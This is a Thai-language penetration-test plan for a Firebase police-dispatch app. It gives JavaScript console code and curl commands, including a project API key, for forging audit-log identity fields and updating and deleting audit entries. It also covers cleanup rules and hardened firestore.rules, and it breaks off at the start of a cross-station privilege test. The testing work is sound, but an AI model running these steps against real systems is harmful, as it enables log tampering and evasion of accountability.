- หนังสืออนุญาตจากผู้สอน/เจ้าของระบบ และทำบน test data ของตัวเองเท่านั้น ห้ามแตะ/แก้/ลบ audit entry ปฏิบัติงานจริง (ข้อนี้คือเหตุผลที่ต้องเลิกใช้วิธีของ checklist B4 ที่ไปอ่าน audit จริงด้วย limit(1).get() แล้ว update)
- (สำหรับ REST/curl) ID token ของบัญชีทดสอบจาก DevTools: await firebase.auth().currentUser.getIdToken() — ถือเป็น credential อายุ ~1 ชม.
- ไม่จำเป็นต้องมีบัญชีที่สอง: เนื่องจากกฎที่เสนอตั้ง update,delete: if false แบบ global การเป็นเจ้าของ doc จึงไม่มีผลต่อผล update/delete อยู่แล้ว การทดสอบบน doc ของตัวเองให้ข้อสรุปเทียบเท่าการทดสอบ cross-user (และปลอดภัยกว่า)

**เครื่องมือ:**
- Chrome DevTools Console บน https://police-rtm62-cr.web.app/ หลัง login (Firebase SDK v10.12.2 compat: firebase.firestore(), firebase.auth(), firebase.firestore.FieldValue.serverTimestamp())
- Chrome DevTools Network tab (หรือ Burp) — จับคำขอ Write จริงของแอปที่สร้าง audit เพื่อดูชื่อฟิลด์จริง (recon ที่เชื่อถือได้ แทนการอ่าน collection ซึ่งถูกปิด)
- curl — ทดสอบผ่าน Firestore REST API แนบ ID token เพื่อพิสูจน์ว่า control enforcement อยู่ที่ rules ไม่ใช่แค่ UI
- Burp Suite (optional) — ยืนยันซ้ำที่ชั้น HTTP
- Firebase Console / Admin SDK (เฉพาะผู้สอน/แอดมิน) — จำเป็นสำหรับลบ POC doc ที่สร้างสำเร็จ กรณีระบบปลอดภัยด้าน delete (ผู้ทดสอบลบเองไม่ได้)

**ขั้นตอน:**

**1. Setup & ยืนยัน identity ของบัญชีทดสอบ (ต้องออนไลน์): login ด้วย PATROL_MOBILE, อ่าน users/{uid} ของตัวเอง (กฎอนุญาตอ่านเอกสารตัวเอง) เพื่อรู้ uid/role/station จริง ไว้ทำ control create และตีความผล**

```js
const db = firebase.firestore(), auth = firebase.auth();
const me = auth.currentUser;
if (!me) throw new Error('ยังไม่ได้ login — login ด้วยบัญชี PATROL_MOBILE ก่อน');
console.log('uid =', me.uid, '| email =', me.email);
const myProfile = (await db.collection('users').doc(me.uid).get({source:'server'})).data();
console.log('role =', myProfile.role, '| station =', myProfile.station); // ควรเป็น PATROL_MOBILE
```

_ผลที่ควรเห็น:_ เห็น uid/email/role/station ของตัวเอง ยืนยัน role = PATROL_MOBILE. ถ้า currentUser เป็น null ให้หยุดและ login ก่อน

**2. Recon ชื่อฟิลด์จริงของ audit แบบเชื่อถือได้ — อย่าใช้ db.collection('audit').get() เป็นตัวตัดสิน เพราะ read ของ audit ถูกปิดสำหรับ PATROL_MOBILE อยู่แล้ว (จะได้ permission-denied ซึ่งไม่เกี่ยวกับ write/tamper). ให้ดูชื่อฟิลด์จริงจากคำขอ Write ที่แอปสร้างเองผ่าน Network/Burp**

```bash
// 1) เปิด DevTools > Network (หรือ Burp) แล้วทำงานปกติในแอปที่ทำให้เกิด audit (เช่น รับเหตุ/สั่งการ)
//    จับคำขอ POST/commit ไป firestore.googleapis.com แล้วดู payload เพื่อรู้ชื่อฟิลด์จริง
//    คาดว่ามีอย่างน้อย: uid, station, และฟิลด์บรรยาย (น่าจะชื่อ 'reason' หรือ 'actor' — ไม่ใช่ 'action' ตามที่เดา)
// 2) (optional) ยืนยัน read-side control ไว้เป็นหลักฐานเฉย ๆ ไม่ใช้ตัดสิน tamper:
try { await db.collection('audit').limit(1).get({source:'server'}); console.log('audit READ: allowed (บัญชีนี้มีสิทธิ์อ่าน audit)'); }
catch(e){ console.log('audit READ: denied ->', e.code, '(คาดไว้สำหรับ PATROL_MOBILE)'); }
```

_ผลที่ควรเห็น:_ ได้ชื่อฟิลด์จริงจาก Network/Burp เพื่อใช้ประกอบ payload ให้ตรง schema. การ READ ได้ permission-denied ถือว่า 'ปกติ/คาดไว้' สำหรับ PATROL_MOBILE — ห้ามสรุปว่า 'ปลอดภัยด้าน tamper' จากข้อนี้. ห้าม dump เนื้อหา audit จริง (มี PII)

**3. [Core A — forge OTHER uid] สร้าง audit โดยตั้ง uid เป็น sentinel ที่ไม่ใช่ auth.uid. ตัดสินผลจากการ resolve/reject ของ add() เอง (ออนไลน์) ไม่อ่านกลับ (read audit ถูกปิด)**

```js
let idA = null;
try {
  const ref = await db.collection('audit').add({
    uid: 'POC-F04-OTHER-UID',                 // จงใจ != auth.uid
    station: 'POC-F04-OTHER-STN',
    reason: 'POC-TEST-F04 forge-other-uid DO-NOT-TRUST', // ปรับชื่อฟิลด์บรรยายตาม step 2
    ts: firebase.firestore.FieldValue.serverTimestamp()
  });
  idA = ref.id;
  console.log('A) FORGE-OTHER-UID: ALLOWED (server ack) id =', idA, '<< จด id ไว้ cleanup/แจ้งแอดมิน');
} catch(e){ console.log('A) FORGE-OTHER-UID: DENIED ->', e.code, e.message); }
```

_ผลที่ควรเห็น:_ ช่องโหว่: ALLOWED (promise resolve ขณะออนไลน์ = server ยอมรับ) => ปลอม uid ของผู้อื่นในบันทึกได้. ปลอดภัย(เฉพาะ vector นี้): DENIED ด้วย code 'permission-denied' => กฎผูก uid==auth.uid จริง. หมายเหตุ: การ DENIED ที่นี่ยังไม่พอสรุปว่า audit integrity ปลอดภัย — ต้องทำ step B ต่อ

**4. [Core B — KEY: forge actor/station ด้วย uid ตัวเอง] จุดที่กฎที่เสนอ (ผูกแค่ uid) ยังไม่ปิด: สร้าง audit ที่ uid = ของเราจริง แต่ actor/station = ค่าปลอม เพื่อพิสูจน์ว่า attribute การกระทำไปสถานี/เจ้าหน้าที่อื่นได้หรือไม่**

```js
let idB = null;
try {
  const ref = await db.collection('audit').add({
    uid: me.uid,                               // ของเราจริง -> ผ่านกฎ uid==auth.uid
    station: 'POC-F04-OTHER-STN',              // แต่ปลอม station
    actor: 'POC-F04-FAKE-ACTOR',               // และปลอมผู้กระทำ (ถ้า schema มีฟิลด์นี้)
    reason: 'POC-TEST-F04 forged-attribution (own uid / fake station+actor)',
    ts: firebase.firestore.FieldValue.serverTimestamp()
  });
  idB = ref.id;
  console.log('B) OWN-UID + FORGED actor/station: ALLOWED id =', idB, '<< residual finding (กฎผูกแค่ uid)');
} catch(e){ console.log('B) OWN-UID + FORGED actor/station: DENIED ->', e.code); }
```

_ผลที่ควรเห็น:_ finding (Medium): ALLOWED => ปลอม actor/station ขณะฝัง uid ตัวเองได้ = ผู้สืบสวนที่อ่าน actor/station ถูกหลอก ทั้งที่กฎ 'ผ่าน' แล้ว (ตรงกับ integrity gap ของ report/firestore.rules). ปลอดภัยเต็มรูป: DENIED => กฎผูก actor/station กับโปรไฟล์จริงด้วย (เข้มกว่ากฎที่เสนอ)

**5. [Control C — self create] สร้าง audit ด้วย identity จริงทั้งหมด เพื่อ (1) ยืนยันว่า create ทำงานได้ และ (2) แยกสาเหตุการ deny ของ A/B ว่าเป็น identity binding จริงหรือแค่ shape/field ผิด. หมายเหตุ: self-create ที่ 'ผ่าน' คือพฤติกรรมที่แอปตั้งใจ (แอปเขียน audit ในนามผู้ล็อกอิน) จึงไม่ใช่ finding เดี่ยว ๆ**

```js
let idC = null;
try {
  const ref = await db.collection('audit').add({
    uid: me.uid, station: myProfile.station,
    reason: 'POC-TEST-F04 control-entry',
    ts: firebase.firestore.FieldValue.serverTimestamp()
  });
  idC = ref.id;
  console.log('C) CONTROL self-create: ALLOWED id =', idC, '(พฤติกรรมที่ตั้งใจ)');
} catch(e){ console.log('C) CONTROL self-create: DENIED ->', e.code, '(ถ้า A/B denied ด้วย สงสัย shape/field ผิด -> ดู step 2)'); }
```

_ผลที่ควรเห็น:_ ตีความ: (ก) A DENIED + B ALLOWED => ปลอม uid ไม่ได้ แต่ปลอม actor/station ได้ = residual Medium. (ข) A ALLOWED => ปลอม uid ได้ = High. (ค) A+B DENIED แต่ C ALLOWED => identity ถูกผูกแน่น (ดีสุด). (ง) A+B+C DENIED ทั้งหมด => create ถูกปิดสนิท หรือ field/shape ไม่ตรง — ปรับ payload ตาม field จริงจาก step 2 ก่อนสรุป

**6. [Core UPDATE] ลองแก้ entry โดยใช้ doc ที่เราสร้างเองเป็นเป้า (idB > idC > idA ตามที่สร้างสำเร็จ) ไม่แตะ audit จริง. ตัดสินจากผลของ update() เอง (ไม่อ่านกลับ เพราะ read audit ถูกปิด)**

```js
const tgt = idB || idC || idA;
console.log('update target =', tgt);
if (!tgt) { console.log('ไม่มี doc ให้แก้ (create ถูก deny ทั้งหมด) — ข้าม'); }
else {
  try { await db.collection('audit').doc(tgt).update({ reason:'POC-TEST-F04 TAMPERED' });
        console.log('UPDATE: ALLOWED -> audit แก้ได้ (ควรเป็น update: if false)'); }
  catch(e){ console.log('UPDATE: DENIED ->', e.code); }
}
```

_ผลที่ควรเห็น:_ ช่องโหว่: ALLOWED => audit ไม่ immutable แก้ได้. ปลอดภัย: DENIED 'permission-denied' => update ถูกปิด (ตรงกับกฎที่เสนอ update,delete: if false)

**7. [Core DELETE] ลองลบ doc เป้าเดิมของเราเอง (ถ้า ALLOWED จะทำหน้าที่ cleanup ของ doc นั้นในตัว). ตัดสินจากผลของ delete() เอง**

```js
if (!tgt) { console.log('ไม่มี doc ให้ลบ — ข้าม'); }
else {
  try { await db.collection('audit').doc(tgt).delete();
        console.log('DELETE: ALLOWED -> ลบร่องรอยได้ (ควรเป็น delete: if false); doc ถูกลบแล้ว'); }
  catch(e){ console.log('DELETE: DENIED ->', e.code, '(ปลอดภัย; แต่ doc A/B/C ที่สร้างสำเร็จจะลบเองไม่ได้ -> แจ้งแอดมินตาม cleanup)'); }
}
```

_ผลที่ควรเห็น:_ ช่องโหว่ร้ายแรง: ALLOWED => ลบร่องรอย audit ได้. ปลอดภัย: DENIED => append-only. คำเตือน: ถ้า DELETE ถูกปิดแต่ create ผ่าน จะมี POC doc ค้างที่ผู้ทดสอบลบเองไม่ได้ (read ก็ปิด) — ต้องให้แอดมินลบ

**8. [REST/curl variant] ทดสอบ create(forge)/update/delete ซ้ำผ่าน Firestore REST แนบ ID token เพื่อพิสูจน์ว่า control อยู่ที่ rules ไม่ใช่แค่ UI. ตัดสินจาก HTTP status ของคำขอเขียนเอง (REST GET อ่านกลับก็ถูกปิดเช่นกัน)**

```bash
# ดึง ID token ใน Console (ความลับ ~1 ชม. อย่าใส่ screenshot): await firebase.auth().currentUser.getIdToken()
TOKEN='<PASTE_ID_TOKEN>'
KEY='AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc'
BASE='https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents'

# A) forge other uid ผ่าน REST
curl -i -X POST "$BASE/audit?key=$KEY" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data '{"fields":{"uid":{"stringValue":"POC-F04-OTHER-UID"},"station":{"stringValue":"POC-F04-OTHER-STN"},"reason":{"stringValue":"POC-TEST-F04 forge-via-REST"}}}'
# -> คัดลอกส่วนท้ายของ field "name" ใน response มาเป็น DOC
DOC='<PASTE_DOC_ID_FROM_RESPONSE>'

# update เฉพาะ field reason
curl -i -X PATCH "$BASE/audit/$DOC?key=$KEY&updateMask.fieldPaths=reason" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data '{"fields":{"reason":{"stringValue":"POC-TEST-F04 TAMPERED-REST"}}}'

# delete (เป็น cleanup ของ REST path ถ้า delete ผ่าน)
curl -i -X DELETE "$BASE/audit/$DOC?key=$KEY" -H "Authorization: Bearer $TOKEN"
```

_ผลที่ควรเห็น:_ ช่องโหว่: HTTP 200 ต่อคำสั่ง. ปลอดภัย: HTTP 403 body "status":"PERMISSION_DENIED". ข้อควรระวัง: (1) ต้องแนบ Authorization เสมอ — ถ้าลืมจะได้ 401/403 ด้วยเหตุผล unauth คนละเรื่อง; (2) REST POST ธรรมดา 'ตั้ง serverTimestamp ไม่ได้' (ต้องใช้ endpoint :commit + setToServerValue:REQUEST_TIME) — กฎที่เสนอไม่ต้องการ ts จึงไม่กระทบ แต่ถ้ากฎจริงบังคับ ts==request.time จะ deny เพราะ ts หาย ไม่ใช่เพราะ identity

**9. (Optional, Burp) ยืนยันซ้ำชั้น HTTP: ใช้ Burp จับคำขอเขียน audit จริงของแอป ส่งเข้า Repeater แก้ field identity หรือเปลี่ยน method เป็น PATCH/DELETE บน path audit/<id> แล้ว replay**

```js
(ไม่มีคำสั่งเดียว) ใน Burp Repeater: แก้ค่า uid/actor/station หรือ method/path ของคำขอเขียน audit แล้วส่ง สังเกต HTTP status
```

_ผลที่ควรเห็น:_ 200 = เขียน/แก้ได้ (ช่องโหว่); 403 = ถูกบล็อก. หมายเหตุ: Firestore SDK มักใช้ Write/Listen channel (gRPC-Web/stream) ซึ่ง replay ยากกว่า REST — แนะนำใช้ curl (step ก่อนหน้า) เป็นหลัก


**❌ ผลเมื่อมีช่องโหว่:** พบช่องโหว่เมื่อ (อย่างน้อยหนึ่งข้อ โดยตัดสินจาก 'ผลของคำสั่งเขียนเอง' — promise resolve ขณะออนไลน์ หรือ HTTP 200 — ไม่ใช่การอ่านกลับ เพราะ read ของ audit ถูกปิดสำหรับ PATROL_MOBILE อยู่แล้ว): (A) FORGE-OTHER-UID create = ALLOWED/200 => ปลอม uid ของผู้อื่นได้ (High); (B) OWN-UID + FORGED actor/station create = ALLOWED => attribute การกระทำไปสถานี/เจ้าหน้าที่อื่นได้ทั้งที่กฎ 'ผ่าน' (residual Medium — ตรงกับที่รายงานเตือนว่า actor/station เขียนเป็นค่าใดก็ได้); (C) UPDATE = ALLOWED => audit แก้ได้ (ไม่ immutable); (D) DELETE = ALLOWED => ลบร่องรอยได้. สรุป: audit trail ถูกปลอม/แก้/ลบ หรือถูก attribute ผิดได้โดยผู้ใช้สิทธิ์ต่ำ => ใช้เป็นหลักฐาน/accountability ไม่ได้. เป็นช่องโหว่แม้พบเพียงบางข้อ (partial finding ก็คือ finding)

**✅ ผลเมื่อปลอดภัย:** ปลอดภัย (ครบถ้วน) เมื่อ: (A) FORGE-OTHER-UID create ถูกปฏิเสธด้วย FirebaseError 'permission-denied' / HTTP 403 PERMISSION_DENIED; (B) OWN-UID + FORGED actor/station create ก็ถูกปฏิเสธ (กฎผูก actor/station กับโปรไฟล์จริง); (C) UPDATE ถูกปฏิเสธ; (D) DELETE ถูกปฏิเสธ. โดย (C)+(D) ถูกปฏิเสธ = audit เป็น append-only/immutable. ส่วน CONTROL self-create (uid/station จริงของตัวเอง) ที่ 'ผ่าน' ถือว่าปกติ — เป็นพฤติกรรมที่แอปออกแบบไว้ (แอปเขียน audit ในนามผู้ล็อกอิน) ไม่ใช่ finding เดี่ยว ๆ. คำเตือนตีความ: 'กฎที่เสนอ' ใน report/firestore.rules ปิดได้แค่ (A),(C),(D) แต่ปล่อย (B) ผ่าน — ถ้าผลออกมาแบบนี้ (A/C/D denied แต่ B allowed) ระบบ 'ตรงตามกฎที่เสนอ' แต่ยังมี residual Medium ให้รายงาน. เกณฑ์ตัดสิน: permission-denied (SDK) / HTTP 403 "PERMISSION_DENIED" (REST) = secure สำหรับ vector นั้น

**หลักฐานที่ต้องเก็บ:**
- Screenshot console ของ step A/B/C/UPDATE/DELETE ที่เห็นผลลัพธ์ชัด (ALLOWED พร้อม doc id, หรือ DENIED พร้อม code). เน้น: หลักฐานคือ 'ผลของคำสั่งเขียน' (promise resolve/reject) ไม่ใช่การอ่านกลับ — เพราะ read audit ถูกปิดสำหรับ PATROL_MOBILE
- กรณีปลอดภัย: screenshot error เต็ม ๆ ที่มี code 'permission-denied' หรือ REST response HTTP 403 + "PERMISSION_DENIED"
- HTTP status line + body ของ curl ทั้ง 3 คำสั่ง (create/update/delete)
- doc id ของ POC doc ทุกตัวที่สร้างสำเร็จ (idA, idB, idC, DOC จาก REST) — จำเป็นมากเพื่อส่งให้แอดมินลบ เพราะถ้า delete ถูกปิดผู้ทดสอบลบเองไม่ได้
- วัน-เวลาที่ทดสอบ + ชื่อ project/environment (police-rtm62-cr) + role ของบัญชีที่ใช้ (PATROL_MOBILE)
- PII REDACTION: ถ้าใช้บัญชีสิทธิ์สูงกว่า (เช่น DUTY_20/STATION_CMD) อ่าน audit เพื่อยืนยันใด ๆ ให้ปิดทับ ชื่อ-สกุล/email/เบอร์/uid จริง/ชื่อสถานีจริง/รายละเอียดผู้แจ้ง 191 ทั้งหมด; ปล่อยเห็นเฉพาะค่า sentinel POC-* และ identifier ของบัญชีทดสอบตัวเอง. ห้าม dump เนื้อหา audit จริงลงรายงาน
- ID token: ห้ามแสดงในหลักฐาน (credential ~1 ชม.) — บันทึกแค่ 'ใช้ token ของบัญชีทดสอบ X' แล้วปล่อยหมดอายุหลังทดสอบ

**🧹 การคืนค่า (Cleanup):** บังคับทำ (PoC มีการเขียนข้อมูล และ audit ออกแบบเป็น append-only จึงมักลบเองไม่ได้): 1) ถ้า DELETE = ALLOWED (ระบบมีช่องโหว่ด้าน delete) ให้ลบ POC doc ที่สร้างทั้งหมดด้วยตัวเอง — การลบนี้เป็นทั้งหลักฐานช่องโหว่และ cleanup ในตัว: for (const id of [idA, idB, idC].filter(Boolean)) { try { await db.collection('audit').doc(id).delete(); console.log('cleaned', id); } catch(e){ console.log('cleanup FAILED', id, e.code); } } และลบ DOC จาก REST ด้วยคำสั่ง DELETE ใน step REST. 2) ถ้า DELETE = DENIED (ระบบปลอดภัย/append-only) แต่ create ผ่าน => POC doc จะค้างและผู้ทดสอบลบเองไม่ได้ (read ก็ถูกปิด) => ต้องส่ง doc id ทั้งหมด (idA/idB/idC/DOC) + field บรรยายที่ขึ้นต้น 'POC-TEST-F04' ให้ผู้สอน/แอดมินลบผ่าน Firebase Console หรือ Admin SDK (จัดเตรียมช่องทางนี้ไว้ก่อนเริ่มทดสอบตาม preconditions). 3) ลดจำนวน doc ที่สร้างให้น้อยที่สุด: step A ถูก deny จะไม่สร้างอะไร; สร้างจริงอย่างมากคือ idB และ idC; ให้ UPDATE/DELETE ใช้ doc เดิมเหล่านั้น อย่าสร้าง doc ใหม่. 4) ไม่ใช้บัญชีที่สองและไม่แตะ doc ของผู้อื่น (เพราะ update,delete:if false ทำให้ cross-user ให้ผลเดียวกับ own-doc อยู่แล้ว). 5) ปิดท้าย: sign out บัญชีทดสอบ. ตลอดทุกขั้นตอนไม่แตะ/แก้/ลบ audit entry ปฏิบัติงานจริง (หมายเหตุ: ห้ามใช้วิธีของ checklist B4 เดิมที่ไปอ่าน audit จริงด้วย limit(1).get() แล้ว update — นั่นแก้ข้อมูลปฏิบัติงานจริงและย้อนไม่ได้)

**⚠️ กับดัก False-Positive/Negative:** กับดักที่ทำให้สรุปผิด: 1) READ-BACK trap (สำคัญสุด — แก้จาก draft เดิม): read ของ collection audit ถูกปิดสำหรับ PATROL_MOBILE โดยกฎ (report/firestore.rules บรรทัด 108-109) ดังนั้น get({source:'server'}) บน doc ที่เราเพิ่งสร้างจะโยน 'permission-denied' แม้ create จะสำเร็จ => ห้ามตีความว่า 'create ไม่ติด/ปลอดภัย'. ให้ตัดสินจากการ resolve ของ add()/update()/delete() (ออนไลน์) หรือ HTTP status ของ REST เท่านั้น. 2) Offline/local-cache trap: ต้องออนไลน์และ await promise เสมอ — เมื่อออนไลน์ write จะ resolve ต่อเมื่อ server ยอมรับ และ reject เป็น permission-denied เมื่อถูกปฏิเสธ; doc ที่หายหลัง reload = ไม่ใช่ช่องโหว่. 3) uid-forge vs actor/station-forge: การที่ FORGE-OTHER-UID (step A) ถูก deny 'ยังไม่พอ' สรุปว่า audit integrity ปลอดภัย — เพราะกฎที่เสนอผูกแค่ uid ต้องทดสอบ step B (uid ตัวเอง + actor/station ปลอม) ด้วยเสมอ. 4) Control-create disambiguation: ถ้าแม้แต่ self-create (C) ก็ถูก deny อาจเป็นเรื่อง shape/field ไม่ใช่ identity — ชื่อฟิลด์บรรยายจริงอาจเป็น 'reason' หรือ 'actor' (เห็นใน checklist/รายงาน) ไม่ใช่ 'action' ตามที่เดา; ปรับ payload ให้ตรงของจริงจาก step 2 ก่อนสรุป. 5) Station field-name/missing trap: กฎ read ใช้ resource.data.station — ถ้า doc ที่สร้างไม่มี station ผู้ตรวจสิทธิ์สูงที่มาอ่านยืนยันภายหลังจะอ่านไม่ได้ด้วยเหตุผลคนละเรื่อง อย่าสับสนกับ write control. 6) permission-denied != unavailable/network error: ถ้าเจอ unavailable คือปัญหาเครือข่าย ทดสอบใหม่ตอนออนไลน์ อย่านับเป็น 'ปลอดภัย'. 7) REST ต้องแนบ Authorization ของบัญชีทดสอบ — ลืมแนบจะได้ 401/403 ด้วยเหตุผล unauth คนละอย่าง; และ REST POST ธรรมดาตั้ง serverTimestamp ไม่ได้ (ต้อง :commit + setToServerValue) — สำคัญเฉพาะถ้ากฎจริงบังคับ ts==request.time (กฎที่เสนอ 'ไม่' บังคับ). 8) UI ไม่มีปุ่มแก้/ลบ audit != ปลอดภัย — ช่องโหว่อยู่ที่ rules ต้องทดสอบที่ SDK/REST. 9) client-side validation error != ปลอดภัย — ต้องเป็น server permission-denied/403. 10) เดา random doc id ของผู้อื่นไม่ได้ = security-by-obscurity ไม่ใช่การแก้ อย่าปิดเคสเพราะเหตุนี้. 11) Partial finding ก็คือ finding — ไม่ต้องผ่านครบทุก vector

**🛠️ เชื่อมกับการแก้ไข:** แก้ที่ firestore.rules ของ collection `audit` (จุดควบคุมเดียว เพราะไม่มี backend). กฎที่ 'เสนอ' ในรายงาน (F:\\Code\\try-Hack\\report\\firestore.rules บรรทัด 106-113) ปัจจุบันเป็น:\\n\\n  match /audit/{id} {\\n    allow read:   if isProvinceWide() || ((isDuty20() || isStationCmd()) && myStation() == resource.data.station);\\n    allow create: if signedIn() && request.resource.data.uid == request.auth.uid;   // ผูกแค่ uid\\n    allow update, delete: if false;                                                 // immutable: ดีแล้ว\\n  }\\n\\nจุดที่ยังอ่อน: create ผูกเฉพาะ uid — ปล่อยให้ตั้ง actor/station/ฟิลด์อื่นเป็นค่าใดก็ได้ (ตรงกับที่รายงาน F-04 บรรทัด 165 เตือน). ควรเสริมเป็น:\\n\\n  allow create: if signedIn()\\n    && request.resource.data.uid == request.auth.uid\\n    && request.resource.data.station == me().station            // ผูก station กับโปรไฟล์จริง\\n    && (!( 'actor' in request.resource.data ) || request.resource.data.actor == me().email)  // ผูก actor ถ้ามี\\n    && request.resource.data.ts == request.time                 // กันปลอมเวลา\\n    && request.resource.data.keys().hasOnly(['uid','station','actor','reason','ts','targetId']); // ปรับตาม schema จริง\\n\\nคง allow update, delete: if false ไว้ (append-only). \\n\\nDefense in depth (แนะนำแม้ผลออกมา 'ปลอดภัย' เพราะ integrity ของ audit ขึ้นกับ rules อย่างเดียว): (1) ย้ายการเขียน audit ไป Cloud Function + Admin SDK โดยบันทึก uid/actor/station จาก request.auth (token) ที่เชื่อถือได้ ไม่ใช่จากค่าที่ client ส่ง; (2) เปิด Firebase App Check เพื่อกันการเขียน Firestore ตรงจากนอกแอป; (3) พิจารณา custom claims สำหรับ role แทนการ get() เอกสาร users ซ้ำ. ไฟล์ที่เกี่ยวข้องสำหรับผู้แก้: F:\\Code\\try-Hack\\report\\firestore.rules (กฎที่เสนอ) และจุดเขียน audit ใน rtm-firebase.js ~บรรทัด 453/868 (ไม่อยู่ในโฟลเดอร์งานนี้ ต้องใช้จาก repo ระบบ)

**📝 บันทึกจากการรีวิว (adversarial):** ตรวจแบบ adversarial แล้วแก้สาระสำคัญโดยอ้างหลักฐานในโฟลเดอร์งานจริง (ไม่ได้ execute อะไรต่อระบบจริงตาม safety constraint — เอกสารล้วน):\\n(1) FIX ร้ายแรงสุด — verification bug: draft ใช้ get({source:'server'}) อ่านกลับเพื่อยืนยัน create/update/delete แต่ report/firestore.rules บรรทัด 108-109 ปิด read ของ audit สำหรับ PATROL_MOBILE => read-back จะได้ permission-denied แม้ write สำเร็จ ทำให้สรุปกลับด้าน. เปลี่ยนทุกขั้นให้ตัดสินจากผลของ write operation เอง (promise resolve/reject ขณะออนไลน์ หรือ HTTP status) และเพิ่มคำเตือนเรื่อง read ถูกปิดเป็น false-positive ข้อ 1.\\n(2) ADD — residual finding ที่ draft มองข้าม: report/firestore.rules บรรทัด 110-111 ผูกเฉพาะ uid==auth.uid ไม่ผูก actor/station และรายงาน F-04 บรรทัด 165 ระบุชัดว่าการเขียน actor/station เป็นค่าใดก็ได้คือส่วนหนึ่งของช่องโหว่. draft รวมการปลอม uid+actor+station เป็น test เดียว (ตั้ง sentinel ทั้งสาม) ซึ่งจะถูก deny เพราะ uid แล้วสรุป 'ปลอดภัย' ทั้งที่ actor/station ยังปลอมได้. แยกเป็น step A (forge uid) และ step B (uid ตัวเอง + forge actor/station) พร้อมปรับ safe/vulnerable/severity ให้สะท้อน residual Medium.\\n(3) FIX cleanup: เพราะ secure state = read ปิด + delete:if false ผู้ทดสอบจะลบ POC doc ที่สร้างสำเร็จเองไม่ได้ => เพิ่ม precondition ให้จัดเตรียม admin cleanup ล่วงหน้า และเขียน cleanup ให้แยกกรณี delete-allowed (ลบเอง) กับ delete-denied (แจ้งแอดมิน).\\n(4) FIX recon: draft อ่าน collection audit เพื่อหา field — แต่ read ถูกปิด. เปลี่ยนเป็นจับคำขอ Write จริงของแอปผ่าน Network/Burp; ชี้ว่าฟิลด์บรรยายจริงน่าจะเป็น 'reason'/'actor' (เห็นใน checklist B4 และรายงาน) ไม่ใช่ 'action' ที่ draft เดา — ใช้ชื่อฟิลด์ผิดทำให้ control-create ถูก deny แล้วตีความผิดว่าเป็น identity binding.\\n(5) SIMPLIFY/SAFETY: ตัด step cross-user (บัญชี B) ออก เพราะ update,delete:if false เป็น global การเป็นเจ้าของ doc จึงไม่มีผล — own-doc ให้ข้อสรุปเดียวกันและลดการสร้าง test doc ค้างใน audit.\\n(6) CORRECTNESS เล็กน้อย: ยืนยันว่า SDK compat methods (add/update/delete/get{source}/FieldValue.serverTimestamp) และ REST (POST documents, PATCH updateMask.fieldPaths, DELETE, Bearer token) ถูกต้อง; เพิ่มกับดัก REST ว่า POST ธรรมดาตั้ง serverTimestamp ไม่ได้ (ต้อง :commit) และต้องแนบ Authorization เสมอ.\\n(7) LOGIC: ชี้ว่า self-create ที่สำเร็จคือพฤติกรรมที่แอปตั้งใจ ไม่ใช่ finding เดี่ยว ๆ — ปรับ safeResult ไม่ให้ตีว่า control-create allowed = ช่องโหว่.\\nหมายเหตุเพิ่มเติมถึงผู้ตรวจ: พบว่า checklist เดิม (report/checklist...md ข้อ B4) ใช้ collection('audit').limit(1).get() แล้ว update บน audit 'จริง' — เป็นขั้นตอนที่ไม่ปลอดภัย (แก้ข้อมูลปฏิบัติงานและ read ก็น่าจะถูกปิดด้วย) ควรแก้ checklist ให้ทำบน doc ที่ผู้ทดสอบสร้างเองเช่นเดียวกับ PoC นี้. confidence = medium เพราะมีเฉพาะหลักฐาน client-side + กฎที่ 'เสนอ' (ยังไม่ยืนยันว่า deploy แล้ว) และสถานะในรายงานคือ 'รอยืนยัน'

---

## F-05 — [High] Cross-station invite-code issuance and account approval by a single-station DUTY_20 (Broken Access Control in firestore.rules)

| | |
|---|---|
| **ความรุนแรง** | 🟠 High |
| **ประเภท** | Broken Access Control / Horizontal Privilege Escalation (cross-station tenant isolation) — insecure client-side writes with missing station-binding authorization in firestore.rules (bypass of NFR-21 and FR-106) |
| **ความมั่นใจ** | medium |

**วัตถุประสงค์:** ตรวจว่า firestore.rules ผูกการออก invite code (คอลเลกชัน inviteCodes) และการอนุมัติบัญชี (ตั้ง active:true และ approvedBy บน users/{uid}) ไว้กับ station ของผู้กระทำการหรือไม่ ตาม NFR-21 (PATROL/DUTY20/STATION จัดการเฉพาะสถานีตนเอง) และ FR-106 (บัญชีใหม่ต้องได้รับอนุมัติจาก DUTY_20 ก่อนจึง active) ร้อยเวร20 (DUTY_20) ของสถานี A ต้องทำได้เฉพาะในสถานี A เท่านั้น เป้าหมายคือพิสูจน์ว่า DUTY_20 ของสถานี A สามารถ (ก) สร้าง/แก้ไข invite code ที่ station = สถานี B และ/หรือ (ข) อนุมัติผู้ใช้ pending ที่อยู่สถานี B ได้หรือไม่ หากทำได้แม้ข้อเดียว = Broken Access Control ข้ามสถานี และ bypass การควบคุมอนุมัติแบบผูกสถานีของ FR-106 (F-05) การทดสอบแต่ละชุด (A สำหรับ invite, B สำหรับ approval) ต้องมี control write ของสถานีตนเองที่ 'สำเร็จ' ควบคู่เสมอ เพื่อให้ตัวแปรเดียวที่ต่างคือ station จริง ๆ

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- บัญชีทดสอบ A (actor) ที่อาจารย์จัดให้: role = DUTY_20, station = สถานี A, active = true (ต้องเป็นร้อยเวร20 จริงเพื่อให้มีสิทธิ์ออกโค้ด/อนุมัติภายในสถานีตนเองตามปกติ) ยืนยันด้วย Step 2 — ถ้าเป็น ADMIN/DEPUTY_CMDR/CENTER_191/STATION_CMD ให้หยุดทันที (ดู falsePositiveNotes ข้อ 1)
- บัญชี 'เหยื่อควบคุม' แบบใช้แล้วทิ้ง V_A สำหรับ control ของ Test B: role ระดับต่ำ (เช่น PATROL_MOBILE), station = สถานี A (เดียวกับ actor), active = false (pending) — ใช้พิสูจน์ว่า DUTY_20 A อนุมัติบัญชีสถานีตนเองได้จริง เพื่อแยกตัวแปรให้เหลือเฉพาะ station ต้องทราบ V_A_UID
